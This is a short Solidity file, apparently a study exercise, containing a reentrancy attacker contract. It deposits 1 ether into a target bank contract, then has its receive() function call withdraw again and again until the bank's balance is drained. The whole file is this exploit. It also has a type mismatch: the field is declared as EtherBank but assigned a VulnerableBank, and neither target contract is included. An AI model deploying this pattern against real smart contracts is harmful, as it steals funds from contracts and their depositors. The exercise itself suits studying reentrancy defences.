// my attacker contract
pragma solidity ^0.8.0;

contract MyAttacker {
	EtherBank public bank;
	uint256 public constant AMOUNT = 1 ether;
	
	constructor(address _bankAddress) {
		bank = VulnerableBank(_bankAddress);
	}
	
	function attack() public payable {
		require(msg.value == AMOUNT, " I need 1 eth");
		
		bank.deposit{value: AMOUNT}();
		
		bank.withdraw(AMOUNT);
	}
	
	receive() external payable {
        // If the bank still has money, withdraw again!
        if (address(bank).balance >= AMOUNT) {
            bank.withdraw(AMOUNT);  // Call withdraw AGAIN before the first one finishes!
        }
    }
    
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
		
	